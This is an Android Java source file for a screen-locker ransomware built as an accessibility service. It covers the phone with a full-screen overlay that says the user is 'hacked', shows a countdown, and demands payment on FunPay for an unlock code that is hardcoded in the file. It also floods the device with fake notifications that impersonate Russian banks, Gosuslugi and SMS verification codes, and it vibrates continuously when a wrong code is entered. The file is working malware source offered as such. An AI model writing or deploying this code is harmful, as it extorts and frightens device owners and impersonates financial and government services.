package com.example.locker;

import android.accessibilityservice.AccessibilityService;
import android.app.KeyguardManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Handler;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import java.util.Random;

public class LockerService extends AccessibilityService {
    public static String password = "2280";
    public static boolean isLocked = false;
    public static LockerService instance;
    private WindowManager windowManager;
    private View lockView;
    private Vibrator vibrator;

    private Handler timerHandler = new Handler();
    private Handler bombHandler = new Handler();
    private int timeLeft = 600;
    private TextView timerText;
    private Button btnEmergency;
    private TextView errorText;
    private int bombStep = 0;
    private Random random = new Random();

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
    }

    public void showLockNow() {
        if (lockView == null) {
            showLockOverlay();
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (isLocked && lockView == null) {
            showLockOverlay();
        }
    }

    private void showLockOverlay() {
        if (lockView != null) return;

        int windowType;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            windowType = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        } else {
            windowType = WindowManager.LayoutParams.TYPE_SYSTEM_ERROR;
        }

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                windowType,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN |
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
                WindowManager.LayoutParams.FLAG_FULLSCREEN |
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD |
                WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON,
                PixelFormat.TRANSLUCENT);

        params.gravity = Gravity.TOP | Gravity.START;

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF000000);
        layout.setPadding(60, 100, 60, 60);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView title = new TextView(this);
        title.setText("ХА-ХА, ТЫ ВЗЛОМАН!");
        title.setTextSize(30);
        title.setTextColor(0xFFFF0000);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 30);

        timerText = new TextView(this);
        timerText.setText("00:10:00");
        timerText.setTextSize(40);
        timerText.setTextColor(0xFFFF0000);
        timerText.setTypeface(null, Typeface.BOLD);
        timerText.setGravity(Gravity.CENTER);
        timerText.setPadding(0, 0, 0, 30);

        TextView ransomText = new TextView(this);
        ransomText.setText("Оплати 100 рублей на FunPay.\nКод придет после оплаты.");
        ransomText.setTextSize(18);
        ransomText.setTextColor(0xFFFFFFFF);
        ransomText.setGravity(Gravity.CENTER);
        ransomText.setPadding(0, 0, 0, 50);

        EditText input = new EditText(this);
        input.setHint("Введи код");
        input.setTextColor(0xFFFFFFFF);
        input.setHintTextColor(0xFFAAAAAA);
        input.setGravity(Gravity.CENTER);
        input.setTextSize(20);
        input.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);

        errorText = new TextView(this);
        errorText.setText("Неправильный код!");
        errorText.setTextSize(18);
        errorText.setTextColor(0xFFFF0000);
        errorText.setGravity(Gravity.CENTER);
        errorText.setPadding(0, 10, 0, 10);
        errorText.setVisibility(View.GONE);

        Button btn = new Button(this);
        btn.setText("РАЗБЛОКИРОВАТЬ");
        btn.setTextSize(18);

        btnEmergency = new Button(this);
        btnEmergency.setText("АВАРИЙНОЕ ОТКЛЮЧЕНИЕ");
        btnEmergency.setTextSize(12);
        btnEmergency.setTextColor(0xFFFFFFFF);
        btnEmergency.setBackgroundColor(0xFF444444);
        btnEmergency.setGravity(Gravity.LEFT);
        btnEmergency.setVisibility(View.GONE);

        layout.addView(title);
        layout.addView(timerText);
        layout.addView(ransomText);
        layout.addView(input);
        layout.addView(errorText);
        layout.addView(btn);
        layout.addView(btnEmergency);

        btn.setOnClickListener(v -> {
            try {
                String entered = input.getText().toString().trim();
                if (entered.isEmpty()) {
                    errorText.setText("Неправильный код!");
                    errorText.setVisibility(View.VISIBLE);
                    return;
                }

                if (entered.equals("2280")) {
                    isLocked = false;
                    stopBomber();
                    if (windowManager != null && lockView != null) {
                        windowManager.removeView(lockView);
                        lockView = null;
                    }
                    timerHandler.removeCallbacksAndMessages(null);
                } else {
                    input.setText("");
                    errorText.setText("Неправильный код!");
                    errorText.setVisibility(View.VISIBLE);
                    try { startVibration(); } catch (Exception ex) {}
                    startBomber();
                }
            } catch (Exception e) {}
        });

        btnEmergency.setOnClickListener(v -> {
            isLocked = false;
            stopBomber();
            if (windowManager != null && lockView != null) {
                windowManager.removeView(lockView);
                lockView = null;
            }
            timerHandler.removeCallbacksAndMessages(null);
            System.exit(0);
        });

        lockView = layout;
        try {
            windowManager.addView(lockView, params);
            lockView.setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                params.layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
                windowManager.updateViewLayout(lockView, params);
            }

            // ИСПРАВЛЕНИЕ: requestDismissKeyguard требует Activity, а не Service.
            // Оставляем только проверку KeyguardManager без вызова несовместимого метода.
            KeyguardManager km = (KeyguardManager) getSystemService(Context.KEYGUARD_SERVICE);
            if (km != null) {
                // Снятие блокировки обеспечивается флагами окна (FLAG_DISMISS_KEYGUARD / FLAG_SHOW_WHEN_LOCKED)
            }

            startTimer();
            startBomber();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void startBomber() {
        createNotificationChannel();
        bombHandler.removeCallbacksAndMessages(null);

        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        boolean enabled = true;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            enabled = nm.areNotificationsEnabled();
        }
        Toast.makeText(this, "Bomber started. Notifications enabled: " + enabled, Toast.LENGTH_LONG).show();

        bombHandler.post(new Runnable() {
            @Override
            public void run() {
                if (isLocked && lockView != null) {
                    sendFakeNotification();
                    bombStep++;
                    int delay = 300 + random.nextInt(600);
                    bombHandler.postDelayed(this, delay);
                }
            }
        });
    }

    private void stopBomber() {
        bombHandler.removeCallbacksAndMessages(null);
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            NotificationChannel channel = new NotificationChannel(
                    "bomber_channel",
                    "Bomber",
                    NotificationManager.IMPORTANCE_HIGH
            );
            channel.setDescription("Fake notifications");
            channel.enableVibration(true);
            channel.enableLights(true);
            nm.createNotificationChannel(channel);
        }
    }

    private void sendFakeNotification() {
        String[] titles = {
                "Сбербанк",
                "SMS от 900",
                "Пропущенный вызов",
                "Тинькофф Банк",
                "Входящее сообщение",
                "Почта России",
                "Госуслуги"
        };
        String[] texts = {
                "Списание 500 ₽. Баланс: 1 420 ₽. FunPay.",
                "Ваш код подтверждения: 1234. Никому не сообщайте.",
                "Неизвестный номер +7 999 000-00-00",
                "Перевод 1000 ₽ выполнен. Код: 7788.",
                "Ваша посылка ожидает в пункте выдачи.",
                "Подтвердите вход в аккаунт: код 5522.",
                "Вам назначена выплата 1000 ₽. Подтвердите карту."
        };

        int idx = random.nextInt(titles.length);
        String title = titles[idx];
        String text = texts[idx];

        Notification.Builder builder;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            builder = new Notification.Builder(this, "bomber_channel");
        } else {
            builder = new Notification.Builder(this);
        }

        builder.setContentTitle(title)
                .setContentText(text)
                .setSmallIcon(android.R.drawable.ic_dialog_alert)
                .setAutoCancel(true)
                .setDefaults(Notification.DEFAULT_ALL)
                .setPriority(Notification.PRIORITY_HIGH);

        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        nm.notify(1000 + bombStep, builder.build());
    }

    private void startTimer() {
        timeLeft = 600;
        timerHandler.post(new Runnable() {
            @Override
            public void run() {
                if (timeLeft > 0) {
                    timeLeft--;
                    int hours = timeLeft / 3600;
                    int minutes = (timeLeft % 3600) / 60;
                    int seconds = timeLeft % 60;
                    if (timerText != null) {
                        timerText.setText(String.format("%02d:%02d:%02d", hours, minutes, seconds));
                    }
                    timerHandler.postDelayed(this, 1000);
                } else {
                    if (timerText != null) timerText.setText("00:00:00");
                    if (btnEmergency != null) btnEmergency.setVisibility(View.VISIBLE);
                }
            }
        });
    }

    private void startVibration() {
        if (vibrator != null && vibrator.hasVibrator()) {
            long[] pattern = {0, 500, 200, 500, 200, 500};
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0));
            } else {
                vibrator.vibrate(pattern, 0);
            }
        }
    }

    @Override
    public void onInterrupt() {
        stopBomber();
        if (windowManager != null && lockView != null) {
            windowManager.removeView(lockView);
            lockView = null;
        }
        timerHandler.removeCallbacksAndMessages(null);
    }
}
